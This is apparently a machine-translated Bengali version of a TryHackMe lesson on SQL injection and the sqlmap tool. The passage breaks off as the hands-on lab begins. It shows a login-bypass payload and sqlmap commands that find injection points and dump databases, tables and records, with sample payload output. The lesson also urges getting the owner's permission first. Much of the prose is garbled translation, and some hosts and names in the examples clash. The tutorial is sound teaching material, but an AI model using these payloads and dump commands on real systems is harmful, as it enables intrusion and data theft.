# SQLMap: মৌলিক বিষয়

## ভূমিকা

<div><p>SQL ইনজেকশন একটি প্রচলিত vulnerability এবং দীর্ঘদিন ধরে এটি একটি গরম
cyber security এ বিষয়। এই vulnerability বোঝার জন্য, আমাদের অবশ্যই আগে
একটি database কী এবং ওয়েবসাইটগুলি কীভাবে একটি database এর সাথে ইন্টারঅ্যাক্ট করে তা জানুন৷</p><p>ক database ডেটার একটি সংগ্রহ যা সংরক্ষণ করা যায়, পরিবর্তন করা যায় এবং
পুনরুদ্ধার এটি একটি স্ট্রাকচার্ডে বিভিন্ন অ্যাপ্লিকেশন থেকে ডেটা সঞ্চয় করে
বিন্যাস, স্টোরেজ, পরিবর্তন, এবং পুনরুদ্ধার সহজ এবং দক্ষ করে তোলে।
আপনি প্রতিদিন বেশ কয়েকটি ওয়েবসাইটের সাথে যোগাযোগ করেন। দ website কিছু আছে
ওয়েব পেজ যেখানে user input প্রয়োজন হয় উদাহরণস্বরূপ, ক website সঙ্গে
ক login পৃষ্ঠা আপনাকে আপনার লিখতে বলে credentials, এবং একবার আপনি প্রবেশ করুন
তাদের, এটা চেক করে যদি credentials সঠিক এবং logs আপনি যদি তারা
হয় যতগুলো users log in যে website, এটা কিভাবে website
record এই সব usersএর সময় ডেটা এবং যাচাই করুন authentication
process? এই সব একটি সাহায্যে করা হয় database. এই ওয়েবসাইট
সংরক্ষণ করে যে ডাটাবেস আছে user এবং অন্যান্য তথ্য এবং এটি পুনরুদ্ধার করুন
যখন প্রয়োজন তাই আপনি যখন আপনার প্রবেশ করুন credentials থেকে a websiteএর login
পাতা, website এর সাথে মিথস্ক্রিয়া করে database এই কিনা চেক করতে
credentials সঠিক একইভাবে, যদি আপনি একটি input field অনুসন্ধান করতে
কিছু জন্য, উদাহরণস্বরূপ, একটি input field একটি বইয়ের দোকানের website অনুমতি দেয়
আপনি বিক্রয়ের জন্য উপলব্ধ বই অনুসন্ধান করতে. আপনি যখন কোন অনুসন্ধান করুন
বই, website সাথে যোগাযোগ করবে database আনার জন্য record এর
যে বই এবং এটি প্রদর্শন website.</p><p>এখন, আমরা জানি যে website database কে পুনরুদ্ধার, সঞ্চয় করতে বলে,
বা কোনো ডেটা পরিবর্তন করুন। সুতরাং, কিভাবে এই মিথস্ক্রিয়া সঞ্চালিত হয়? দ
ডাটাবেসগুলি Database ম্যানেজমেন্ট সিস্টেম (DBMS) দ্বারা পরিচালিত হয়, যেমন
MySQL, PostgreSQL, SQLite, বা Microsoft SQL Server। এই সিস্টেম
স্ট্রাকচার্ড Query ভাষা (SQL) বুঝুন। সুতরাং, যেকোনো application বা
website SQL queries ব্যবহার করে যখন database এর সাথে ইন্টারঅ্যাক্ট করে।</p><p><iframe allow="autoplay" allowfullscreen="" src="https://rive.app/s/NQCIoQajSUCBDRpnLmsytQ/embed"></iframe></p><p>এই রুমটি আপনাকে SQL ইনজেকশনের মূল বিষয়গুলি এবং কীভাবে SQL ইনজেকশন চালানোর জন্য একটি স্বয়ংক্রিয় টুল ব্যবহার করতে হয় তা শেখাবে। এটা হবে
এছাড়াও একটি হ্যান্ডস-অন চ্যালেঞ্জের মাধ্যমে বিষয়টিতে কার্যত ডুব দিন।</p><h3><span>শেখার উদ্দেশ্য</span></h3><ul><li>SQL ইনজেকশন vulnerability</li><li>SQLMap টুলের মাধ্যমে SQL ইনজেকশন শিকার করা</li></ul><h3><span>রুম পূর্বশর্ত</span></h3><p>একটি কঠিন থাকার সময় <a href="#">SQL মৌলিক বিষয়</a> জ্ঞান সহায়ক, এই ঘরটি সম্পূর্ণ করার প্রয়োজন নেই।</p></div>

## SQL ইনজেকশন Vulnerability

<div><p>আগের টাস্কে, আমরা ওয়েবসাইট এবং অ্যাপ্লিকেশন কিভাবে অধ্যয়ন
ডাটাবেসের সাথে ইন্টারঅ্যাক্ট করে তাদের ডেটা সঞ্চয়, পরিবর্তন এবং পুনরুদ্ধার করতে a
কাঠামোগত পদ্ধতি। এই টাস্কে, আমরা দেখব কিভাবে এর মধ্যে মিথস্ক্রিয়া হয়
একটি application এবং একটি database SQL queries এর মাধ্যমে ঘটে এবং কীভাবে হয়
আক্রমণকারীরা এই SQL queries ব্যবহার করে SQL ইনজেকশন করতে পারে
আক্রমণ</p><p><b>দ্রষ্টব্য</b>: আমরা এগিয়ে যাওয়ার আগে, দয়া করে নিশ্চিত করুন যে আপনি application মালিকের permission পরে ম্যানুয়াল বা স্বয়ংক্রিয় SQL ইনজেকশন পদ্ধতিগুলি ব্যবহার করে দেখুন৷</p><p><br/><img alt="Database with an injection depicting the exploitation of SQL injection vulnerability." src="https://cdn-images.tryhackme.com/user-uploads/6645aa8c024f7893371eb7ac/room-content/6645aa8c024f7893371eb7ac-1727955724338.png"/></p><p>আসুন একটি login পৃষ্ঠার একটি উদাহরণ নেওয়া যাক যা আপনাকে প্রবেশ করতে বলে
username এবং password থেকে log in। এর নিম্নলিখিত দিয়ে এটি প্রদান করা যাক
তথ্য:</p><p><code>Username: John</code></p><p><code>Password: Un@detectable444</code></p><p>একবার আপনি আপনার username এবং password লিখলে, website পাবে
এটি, আপনার credentials দিয়ে একটি SQL query তৈরি করুন এবং এটি পাঠান
database. </p><div class="terminal-container"><div class="code-block-shell"><pre class="terminal-code language-php"><code class="language-php"><span class="token constant">SELECT</span><span class="token operator">*</span><span class="token constant">FROM</span> users <span class="token constant">WHERE</span> username <span class="token operator">=</span><span class="token string single-quoted-string">'John'</span><span class="token keyword">AND</span> password <span class="token operator">=</span><span class="token string single-quoted-string">'Un@detectable444'</span><span class="token punctuation">;</span></code></pre></div></div><p>এই query database-এ কার্যকর করা হবে। এই query অনুযায়ী,
database একটি user নামে চেক করবে <code>John</code> এবং password এর <code>Un@detectable444</code>. যদি এটি এমন একটি user খুঁজে পায়, তাহলে এটি user এর ফেরত দেবে
application-এ বিশদ বিবরণ। উল্লেখ্য যে উপরের query সফল হবে
শুধুমাত্র যদি প্রদত্ত user এবং পাস উভয়ের মধ্যে একসাথে মিল থাকে
database যেহেতু তারা বুলিয়ান "AND" দ্বারা পৃথক করা হয়েছে৷</p><p>কখনও কখনও, যখন input ভুলভাবে স্যানিটাইজ করা হয়, যার অর্থ user
input বৈধ নয়, আক্রমণকারীরা input ম্যানিপুলেট করতে পারে এবং SQL লিখতে পারে
queries যা database-এ কার্যকর হবে এবং সম্পাদন করবে
attacker এর কাঙ্খিত ক্রিয়াকলাপ। SQL ইনজেকশন একটি খুব ক্ষতিকারক প্রভাব আছে
এই ডিজিটাল বিশ্ব হিসাবে সব সংস্থা তাদের ডেটা সংরক্ষণ করে, সহ
তাদের সমালোচনামূলক তথ্য, ডাটাবেসের ভিতরে, এবং একটি সফল SQL
ইনজেকশন attack তাদের সমালোচনামূলক ডেটা আপস করতে পারে।</p><p>ধরে নেওয়া যাক website login পৃষ্ঠাটিতে আমরা উপরে আলোচনা করেছি input নেই
বৈধতা এবং স্যানিটাইজেশন। এর মানে হল এটি SQL এর জন্য ঝুঁকিপূর্ণ
ইনজেকশন attacker user জন এর password জানে না। তারা প্রদত্ত fields এ নিম্নলিখিত input টাইপ করবে:</p><p><code>Username: John</code></p><p><code>Password: abc' OR 1=1;-- -</code></p><p>এইবার, attacker একটি এলোমেলো স্ট্রিং টাইপ করেছে৷ <code>abc</code> এবং একটি
ইনজেকশনের স্ট্রিং <code>' OR 1=1;-- -</code>. SQL query যেটিকে website পাঠাবে
database এখন নিম্নলিখিত হয়ে উঠবে:</p><div class="terminal-container"><div class="code-block-shell"><pre class="terminal-code language-php"><code class="language-php"><span class="token constant">SELECT</span><span class="token operator">*</span><span class="token constant">FROM</span> users <span class="token constant">WHERE</span> username <span class="token operator">=</span><span class="token string single-quoted-string">'John'</span><span class="token keyword">AND</span> password <span class="token operator">=</span><span class="token string single-quoted-string">'abc'</span><span class="token keyword">OR</span><span class="token number">1</span><span class="token operator">=</span><span class="token number">1</span><span class="token punctuation">;</span><span class="token operator">--</span><span class="token operator">-</span>'<span class="token punctuation">;</span></code></pre></div></div><p>এই বিবৃতিটি আগের SQL query-এর মতো দেখতে কিন্তু এখন যোগ করে
অপারেটরের সাথে আরেকটি শর্ত <code>OR</code>. এই query আছে কিনা দেখবেন
একজন user, জন। তারপর, জন এর password আছে কিনা তা পরীক্ষা করবে <code>abc</code> (যা
তিনি পারেননি কারণ attacker একটি এলোমেলো password প্রবেশ করেছে)।
আদর্শভাবে, query এখানে ব্যর্থ হওয়া উচিত কারণ এটি username এবং উভয়ই আশা করে
password সঠিক হতে হবে, যেহেতু একটি আছে <code>AND</code> তাদের মধ্যে অপারেটর। কিন্তু,
এই query আরেকটি শর্ত আছে, <code>OR</code>, password এবং ক
বিবৃতি <code>1=1</code>. তাদের যেকোনো একটি সত্য হলে পুরো SQL হয়ে যাবে
query সফল। password ব্যর্থ হয়েছে, তাই query পরবর্তী পরীক্ষা করবে
শর্ত, যা কিনা পরীক্ষা করে <code>1=1</code>. আমরা জানি, <code>1=1</code> সবসময় সত্য, তাই
এটি এর আগে প্রবেশ করা এলোমেলো password উপেক্ষা করবে এবং এটি বিবেচনা করবে
বিবৃতিটি সত্য হিসাবে, যা এই query সফলভাবে কার্যকর করবে৷ দ <code>-- -</code> query শেষে যে কোনো মন্তব্য করবে <code>1=1</code>, যার মানে query সফলভাবে কার্যকর হবে, এবং attacker জন এর user account এ লগ ইন করবে।</p><p>এখানে লক্ষ্য করা গুরুত্বপূর্ণ বিষয়গুলির মধ্যে একটি হল একক উদ্ধৃতি ব্যবহার করা <code>'</code> পরে <code>abc</code>. এই একক উদ্ধৃতি ছাড়া,<code>'</code> পুরো স্ট্রিং <code>'abc OR 1=1;-- -'</code> password হিসাবে বিবেচিত হবে, যা উদ্দেশ্য নয়। যাইহোক, যদি আমরা একটি একক উদ্ধৃতি যোগ করি <code>'</code> পরে <code>abc</code>, password দেখতে কেমন হবে৷ <code>'abc' OR 1=1;---'</code>, যা query-এ আসল স্ট্রিং abc জুড়ে দেয় এবং আমাদের একটি যৌক্তিক শর্ত প্রবর্তন করতে দেয় <code>OR 1=1</code>, যা সর্বদা সত্য।</p></div>

## স্বয়ংক্রিয় SQL ইনজেকশন টুল

<div><p>SQL ইনজেকশন attack বহন করার মধ্যে SQL ইনজেকশন application এর ভিতরে vulnerability আবিষ্কার করা এবং database কে ম্যানিপুলেট করা জড়িত। যাইহোক, ম্যানুয়ালি এই সব করা সময় এবং প্রচেষ্টা নিতে পারে।</p><p><strong>দ্রষ্টব্য: </strong>আমরা এগিয়ে যাওয়ার আগে, এটা মনে রাখা অপরিহার্য যে এই টাস্কে ব্যাখ্যা করা commands অ্যাটাকবক্সের ভিতরে কাজ করবে না কারণ এটি শুধুমাত্র ব্যাখ্যার জন্য একটি দুর্বল অনুমান করা URL। যাইহোক, পরবর্তী কাজটি আপনাকে এই attack সম্পাদন করার জন্য একটি দুর্বল URL এর মাধ্যমে একটি ব্যবহারিক স্বাদ দেবে। <br/><br/>SQLMap হল ওয়েব অ্যাপ্লিকেশনগুলিতে SQL ইনজেকশন vulnerabilities সনাক্তকরণ এবং শোষণের জন্য একটি স্বয়ংক্রিয় সরঞ্জাম৷ এটি এই vulnerabilities সনাক্তকরণের process কে সহজ করে। এই টুলটি কিছু Linux ডিস্ট্রিবিউশনের মধ্যে তৈরি করা হয়েছে, কিন্তু এটি না থাকলে আপনি সহজেই এটি ইনস্টল করতে পারেন।</p><p>যেহেতু এটি একটি command-line টুল, তাই এটি ব্যবহার করতে আপনাকে অবশ্যই আপনার Linux OS terminal খুলতে হবে৷ দ <code>--help</code> SQLMap সহ command আপনি ব্যবহার করতে পারেন এমন সমস্ত উপলব্ধ flags তালিকাভুক্ত করবে। আপনি যদি প্রতিটি command-এ ম্যানুয়ালি flags যোগ করতে না চান, তাহলে ব্যবহার করুন<code>--wizard</code> flag SQLMap সহ। আপনি যখন এই flag ব্যবহার করবেন, তখন টুলটি আপনাকে প্রতিটি ধাপে গাইড করবে এবং স্ক্যানটি সম্পূর্ণ করার জন্য প্রশ্ন জিজ্ঞাসা করবে, এটি নতুনদের জন্য একটি নিখুঁত option তৈরি করবে।</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">ইন্টারেক্টিভ উইজার্ড</div><pre class="terminal-code language-shell-session"><code class="language-shell-session"><span class="token command"><span class="token info punctuation"><span class="token user">user@ubuntu</span><span class="token punctuation">:</span><span class="token path">~</span></span><span class="token shell-symbol important">$</span><span class="token bash language-bash">sqlmap <span class="token parameter variable">--wizard</span></span></span><span class="token output">        ___
       __H__
 ___ ___["]_____ ___ ___  {1.2.4#stable}
|_ -| . [)]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

[text removed]

[*] starting at 08:42:50

[08:42:50] [INFO] starting wizard interface
Please enter full target URL (-u):</span></code></pre></div></div><p>দ <code>--dbs</code> flag আপনাকে সমস্ত database নাম বের করতে সাহায্য করে। একবার আপনি database নামগুলি জানতে পারলে, আপনি ব্যবহার করে সেই database এর টেবিল সম্পর্কে তথ্য বের করতে পারেন<code>-D database_name --tables</code>. টেবিলগুলি পাওয়ার পরে, আপনি যদি সেই টেবিলগুলিতে records গণনা করতে চান তবে আপনি ব্যবহার করতে পারেন<code>-D database_name -T table_name --dump</code>. ভিন্ন flags SQLMap টুলে আপনাকে ডাটাবেস থেকে বিস্তারিত তথ্য বের করতে দেয়। এখন, আসুন একটি ব্যবহারিক দৃশ্য গ্রহণ করি এবং উপরের সমস্তগুলি ব্যবহার করি flags থেকে exploit ক web application প্রবন SQL ইনজেকশন</p><p>প্রথম ধাপ হল একটি সম্ভাব্য দুর্বল URL বা request সন্ধান করা। আপনি প্রায়ই কিছু URL গুলি দেখতে পারেন যেগুলি ডেটা পুনরুদ্ধার করতে GET parameters ব্যবহার করে৷ উদাহরণস্বরূপ, একটি URL মত <code>http://sqlmaptesting.local/search?cat=1</code> একটি parameter ব্যবহার করে <code>cat</code> যে মান লাগে <code>1</code>. আপনি যদি ডেটা পুনরুদ্ধারের জন্য URLগুলিতে web application GET parameters ব্যবহার করতে দেখেন, তাহলে আপনি SQLMap টুলে -u flag দিয়ে URL পরীক্ষা করতে পারেন। এটিকে HTTP GET- ভিত্তিক পরীক্ষা বলে মনে করা হয়। অনুসন্ধানগুলি থেকে ডেটা পুনরুদ্ধার করতে application URL-এ GET parameters ব্যবহার করলে এই পদ্ধতি অনুসরণ করা হয়।</p><p>বাস্তব-বিশ্বের পরিস্থিতিতে, অনেক ওয়েব অ্যাপ্লিকেশন user সেশন বজায় রাখতে, authentication প্রয়োগ করতে, বা অ্যাক্সেস নিয়ন্ত্রণ প্রয়োগ করতে কুকিজের উপর নির্ভর করে। এই জাতীয় অ্যাপ্লিকেশনগুলি পরীক্ষা করার সময়, SQLMap-এর সাথে একটি URL প্রদান করা যথেষ্ট নাও হতে পারে, কারণ অপ্রমাণিত অনুরোধগুলিকে পুনঃনির্দেশিত করা যেতে পারে, অস্বীকার করা যেতে পারে বা বিভিন্ন সামগ্রী ফেরত দেওয়া যেতে পারে৷ SQLMap --cookie flag এর মাধ্যমে cookie-ভিত্তিক পরীক্ষা সমর্থন করে, যা আপনাকে session কুকিজ অন্তর্ভুক্ত করতে দেয় (যেমন <code>PHPSESSID</code>, <code>JSESSIONID</code>, অথবা authentication টোকেন) সরাসরি আপনার request-এ। এটি নিশ্চিত করে যে SQLMap একটি সাধারণ user হিসাবে একই প্রমাণীকৃত বা অনুমোদিত প্রসঙ্গে application এর সাথে ইন্টারঅ্যাক্ট করে৷ উদাহরণস্বরূপ, একটি browser এর মাধ্যমে একটি application লগ ইন করার পরে এবং session cookie ক্যাপচার করার পরে, আপনি এটি ব্যবহার করে SQLMap-এ পাস করতে পারেন <code>--cookie="SESSIONID=abcdef123456"</code> সঠিকভাবে ইনজেকশন পয়েন্ট পরীক্ষা করতে যা শুধুমাত্র authentication পরে পৌঁছানো যায়।</p><p>আমরা একটি অনুমিতভাবে দুর্বল website URL ব্যবহার করব: <code>http://sqlmaptesting.local</code> প্রদর্শনের জন্য। ধরুন এই website-এ একটি অনুসন্ধান option আছে, এবং আপনি যখন এই অনুসন্ধান option-এ ক্লিক করুন এবং কিছু অনুসন্ধান করুন, তখন URL হয়ে যাবে। <code>http://sqlmaptesting.local/search/cat=1</code>, যা GET parameter ব্যবহার করে <code>cat=1</code> database থেকে তথ্য বের করতে URL-এ। আমরা জানি, GET parameters আছে এমন URL SQL ইনজেকশনের জন্য ঝুঁকিপূর্ণ হতে পারে; আসুন আমরা এই URL স্ক্যান করে শনাক্ত করি যে এটিতে কোন SQL ইনজেকশন vulnerability আছে কিনা।</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">SQL ইনজেকশনের জন্য URL পরীক্ষা করা হচ্ছে</div><pre class="terminal-code language-shell-session"><code class="language-shell-session"><span class="token command"><span class="token info punctuation"><span class="token user">user@ubuntu</span><span class="token punctuation">:</span><span class="token path">~</span></span><span class="token shell-symbol important">$</span><span class="token bash language-bash">sqlmap <span class="token parameter variable">-u</span> http://sqlmaptesting.local/search/cat<span class="token operator">=</span><span class="token number">1</span></span></span><span class="token output">      __H__
 ___ ___[']_____ ___ ___  {1.2.4#stable}
|_ -| . [,]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

[text removed]
[08:43:49] [INFO] testing connection to the target URL
[08:43:49] [INFO] heuristics detected web page charset 'ascii'
[08:43:49] [INFO] checking if the target is protected by some kind of WAF/IPS/IDS
[08:43:49] [INFO] testing if the target URL content is stable
[08:43:50] [INFO] target URL content is stable
[08:43:50] [INFO] testing if GET parameter 'cat' is dynamic
[text removed]
[08:45:04] [INFO] GET parameter 'cat' appears to be 'MySQL &gt;= 5.0.12 AND time-based blind' injectable 
[text removed]
[08:45:08] [INFO] GET parameter 'cat' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
GET parameter 'cat' is vulnerable. Do you want to keep testing the others (if any)? [y/N] y
sqlmap identified the following injection point(s) with a total of 47 HTTP(s) requests:
---
Parameter: cat (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: cat=1 AND 2175=2175

    Type: error-based
    Title: MySQL &gt;= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: cat=1 AND EXTRACTVALUE(1846,CONCAT(0x5c,0x716a787071,(SELECT (ELT(1846=1846,1))),0x7170766a71))

    Type: AND/OR time-based blind
    Title: MySQL &gt;= 5.0.12 AND time-based blind
    Payload: cat=1 AND SLEEP(5)

    Type: UNION query
    Title: Generic UNION query (NULL) - 11 columns
    Payload: cat=1 UNION ALL SELECT CONCAT(0x716a787071,0x714d486661414f6456787a4a55796b6c7a78574f7858507a6e6a725647436e64496f4965794c6873,0x7170766a71),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- HMgq
---
[08:45:16] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx, PHP 5.6.40
back-end DBMS: MySQL &gt;= 5.1
[text removed]</span></code></pre></div></div><p>উপরের ফলাফল terminal আমাদের দেখান যে বিভিন্ন ধরনের SQL ইনজেকশন, যেমন বুলিয়ান-ভিত্তিক অন্ধ, ত্রুটি-ভিত্তিক, সময়-ভিত্তিক অন্ধ এবং UNION query, লক্ষ্য চিহ্নিত করা হয় URL. এগুলি শোষণের জন্য বিভিন্ন কৌশল SQL ইনজেকশন vulnerability. উদাহরণস্বরূপ, বুলিয়ান-ভিত্তিক অন্ধের মধ্যে SQL ইনজেকশন, SQL query পরিবর্তিত, এবং একটি বুলিয়ান অভিব্যক্তি (এটি সর্বদা সত্য, যেমন, <code>1=1</code>তথ্য বের করতে query এর সাথে ) অন্তর্ভুক্ত করা হয়েছে। যেখানে ত্রুটি-ভিত্তিক SQL ইনজেকশনে, কিছু queries ইচ্ছাকৃতভাবে database দ্বারা প্রেরিত ফলাফলে ত্রুটি তৈরি করতে পরিবর্তন করা হয়েছে৷ এই ত্রুটিগুলি প্রায়ই ডেটা সম্পর্কে মূল্যবান তথ্য ধারণ করে৷ একইভাবে, অন্যান্য SQL ইনজেকশন কৌশলগুলিও exploit এবং database-এ নিযুক্ত করা যেতে পারে।</p><p>command থেকে ফলাফল আমরা আমাদের লক্ষ্যের জন্য কার্যকর করেছি <code>http://sqlmaptesting.local/search/cat=1</code> আমাদের বলুন যে এই URL-এ বিভিন্ন ধরনের SQL ইনজেকশন সম্ভব। আসুন SQLMap-এর flags ব্যবহার করি, যা আমরা আগে অধ্যয়ন করেছি, তাদের exploit করতে এবং database থেকে কিছু মূল্যবান ডেটা বের করি।</p><p>ডাটাবেস আনতে, আমরা flag ব্যবহার করি <code>--dbs</code>. আসুন আমাদের দুর্বল URL দিয়ে এই flag ব্যবহার করে দেখুন:</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">ডাটাবেসের নাম বের করা হচ্ছে</div><pre class="terminal-code language-shell-session"><code class="language-shell-session"><span class="token command"><span class="token info punctuation"><span class="token user">user@ubuntu</span><span class="token punctuation">:</span><span class="token path">~</span></span><span class="token shell-symbol important">$</span><span class="token bash language-bash">sqlmap <span class="token parameter variable">-u</span> http://sqlmaptesting.local/search/cat<span class="token operator">=</span><span class="token number">1</span><span class="token parameter variable">--dbs</span></span></span><span class="token output">       __H__
 ___ ___[(]_____ ___ ___  {1.2.4#stable}
|_ -| . [(]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

[text removed]
[08:49:00] [INFO] resuming back-end DBMS' mysql' 
[08:49:00] [INFO] testing connection to the target URL
[08:49:01] [INFO] heuristics detected web page charset 'ascii'
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: cat (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: cat=1 AND 2175=2175
[text removed]    
[08:49:01] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx, PHP 5.6.40
back-end DBMS: MySQL &gt;= 5.1
[08:49:01] [INFO] fetching database names
available databases [2]:
[*] users
[*] members

[text removed]</span></code></pre></div></div><p>উপরের command চালানোর পরে, আমরা দুটি database নাম পেয়েছি। নির্বাচন করুন  <code>users</code> database এবং এর ভিতরে টেবিলগুলি আনুন৷ আমরা database কে flag এর পরে সংজ্ঞায়িত করব<code>-D</code> এবং ব্যবহার করুন<code>--tables</code> flag সব table নামগুলো বের করতে শেষে।</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">টেবিল নিষ্কাশন</div><pre class="terminal-code language-shell-session"><code class="language-shell-session"><span class="token command"><span class="token info punctuation"><span class="token user">user@ubuntu</span><span class="token punctuation">:</span><span class="token path">~</span></span><span class="token shell-symbol important">$</span><span class="token bash language-bash">sqlmap <span class="token parameter variable">-u</span> http://sqlmaptesting.local/search/cat<span class="token operator">=</span><span class="token number">1</span><span class="token parameter variable">-D</span><span class="token function">users</span><span class="token parameter variable">--tables</span></span></span><span class="token output">       __H__
 ___ ___[(]_____ ___ ___  {1.2.4#stable}
|_ -| . ["]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

[text removed]
[08:50:46] [INFO] resuming back-end DBMS' mysql' 
[08:50:46] [INFO] testing connection to the target URL
[08:50:46] [INFO] heuristics detected web page charset 'ascii'
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: cat (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: cat=1 AND 2175=2175
[text removed]
[08:50:46] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx, PHP 5.6.40
back-end DBMS: MySQL &gt;= 5.1
[08:50:46] [INFO] fetching tables for database: 'users'
Database: acuart
[3 tables]
+-----------+
| johnath   |
| alexas    |
| thomas    |     
+-----------+

[text removed]</span></code></pre></div></div><p>এখন যেহেতু আমাদের কাছে database-এর সমস্ত উপলব্ধ table নাম রয়েছে, আসুন records-কে ডাম্প করা যাক <code>thomas</code> table. এটি করার জন্য, আমরা database এর সাথে সংজ্ঞায়িত করব <code>-D</code> flag, table এর সাথে <code>-T</code> flag, এবং table এর records বের করার জন্য, আমরা ব্যবহার করব <code>--dump</code> flag.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">একটি table থেকে records বের করা হচ্ছে</div><pre class="terminal-code language-shell-session"><code class="language-shell-session"><span class="token command"><span class="token info punctuation"><span class="token user">user@ubuntu</span><span class="token punctuation">:</span><span class="token path">~</span></span><span class="token shell-symbol important">$</span><span class="token bash language-bash">sqlmap <span class="token parameter variable">-u</span> http://sqlmaptesting.thmsearch/cat<span class="token operator">=</span><span class="token number">1</span><span class="token parameter variable">-D</span><span class="token function">users</span><span class="token parameter variable">-T</span> thomas <span class="token parameter variable">--dump</span></span></span><span class="token output">       __H__
 ___ ___[(]_____ ___ ___  {1.2.4#stable}
|_ -| . [(]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

[text removed]
[08:51:48] [INFO] resuming back-end DBMS' mysql' 
[08:51:48] [INFO] testing connection to the target URL
[08:51:49] [INFO] heuristics detected web page charset 'ascii'
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: cat (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: cat=1 AND 2175=2175
[text removed]
[08:51:49] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Nginx, PHP 5.6.40
back-end DBMS: MySQL &gt;= 5.1
[08:51:49] [INFO] fetching columns for table 'thomas' in database 'users'
[08:51:49] [INFO] fetching entries for table 'thomas' in database' users'
[08:51:49] [INFO] recognized possible password hashes in column 'passhash'
do you want to store hashes to a temporary file for eventual further processing n
do you want to crack them via a dictionary-based attack? [Y/n/q] n
Database: users
Table: thomas
[1 entry]
+---------------------+------------+---------+
| Date                | name       | pass    |    
+---------------------+------------+----------
| 09/09/2024          | Thomas CyberLab | testing |    
+---------------------+------------+---------+

[text removed]</span></code></pre></div></div><p>যাইহোক, অসদৃশ URL উপরে পরীক্ষার জন্য ব্যবহৃত, আপনি ব্যবহার করতে পারেন POST-ভিত্তিক পরীক্ষা, যেখানে application তে ডেটা পাঠায় requestএর পরিবর্তে এর শরীর URL. এর উদাহরণ হতে পারে login ফর্ম, রেজিস্ট্রেশন ফর্ম, ইত্যাদি। এই পদ্ধতি অনুসরণ করার জন্য, আপনাকে অবশ্যই বাধা দিতে হবে POST request উপর login অথবা নিবন্ধন পৃষ্ঠা এবং একটি পাঠ্য হিসাবে সংরক্ষণ করুন file. আপনি নিম্নলিখিত ব্যবহার করতে পারেন command থেকে input যে request পাঠ্যে সংরক্ষিত file SQLMap টুলে:</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">একটি আটকানো request পরীক্ষা করা হচ্ছে</div><pre class="terminal-code language-shell-session"><code class="language-shell-session"><span class="token command"><span class="token info punctuation"><span class="token user">user@ubuntu</span><span class="token punctuation">:</span><span class="token path">~</span></span><span class="token shell-symbol important">$</span><span class="token bash language-bash">sqlmap <span class="token parameter variable">-r</span> intercepted_request.txt      </span></span><br/></code></pre></div></div><p><strong>দ্রষ্টব্য:</strong> কীভাবে POST অনুরোধগুলিকে আটকাতে এবং ক্যাপচার করতে হয় তা শেখা এই রুমের জন্য সুযোগের বাইরে।</p></div>

## ব্যবহারিক ব্যায়াম

<div><p>এই কাজটিতে, আমরা আপনার জন্য একটি দুর্বল web application সংযুক্ত করেছি
SQL ইনজেকশন vulnerabilities পরীক্ষা করুন। এর শুরু করা যাক <strong>ল্যাব মেশিন</strong> টিপে <strong>ল্যাব মেশিন চালু করুন</strong> button নীচে দেওয়া হয়েছে। মেশিনটি শুরু হবে, এবং একটি IP address আপনার কাছে প্রদর্শিত হবে। আপনি এখন ক্লিক করে attack বক্স খুলতে পারেন <b>AttackBox শুরু করুন</b> শীর্ষে button। অ্যাটাকবক্স আপনার জন্য বিভক্ত দৃশ্যে খুলবে। আপনি SQLMap টুলের মাধ্যমে SQL ইনজেকশনটি বহন করতে এই মেশিনটি ব্যবহার করবেন।</p><p><b>দ্রষ্টব্য: </b>এই কাজের জন্য AttackBox ব্যবহার করার জন্য এটি অত্যন্ত সুপারিশ করা হয়।</p><p>web application এর একটি login পৃষ্ঠা রয়েছে যা এখানে হোস্ট করা হয়েছে <code>http://MACHINE_IP/ai/login</code>. আপনি যখন এই URL এ যান, তখন আপনি একটি login পৃষ্ঠা দেখতে পাবেন যা SQL ইনজেকশনের জন্য ঝুঁকিপূর্ণ।</p><p><img alt="Login page of a website that is vulnerable to SQL injection." src="https://cdn-images.tryhackme.com/user-uploads/6645aa8c024f7893371eb7ac/room-content/6645aa8c024f7893371eb7ac-1728644371711.png"/><br/></p><p><br/></p><p>আগের টাস্কে আমরা দেখেছি যে যদি আমরা GET parameters দেখতে পাই
URL, তারা SQL ইনজেকশনের জন্য ঝুঁকিপূর্ণ হতে পারে এবং আমরা অনুলিপি করতে পারি
যে URL SQLMap এর সাথে এটি ব্যবহার করতে। আমরা আরও দেখেছি যে যদি একটি POST থাকে
request এবং ডেটা URL এর পরিবর্তে শরীরের ভিতরে পাঠানো হয়, আমরা করতে পারি
request আটকান এবং এটিকে exploit এবং SQL করতে SQLMap টুলের সাহায্যে ব্যবহার করুন
ইনজেকশন vulnerability, যদি থাকে।</p><p>যাইহোক, এই কাজটিতে, login পৃষ্ঠায়, আমরা GET ব্যবহার করেছি
অনুরোধ, কিন্তু এই request-এর parameters URL-এ দৃশ্যমান নয়
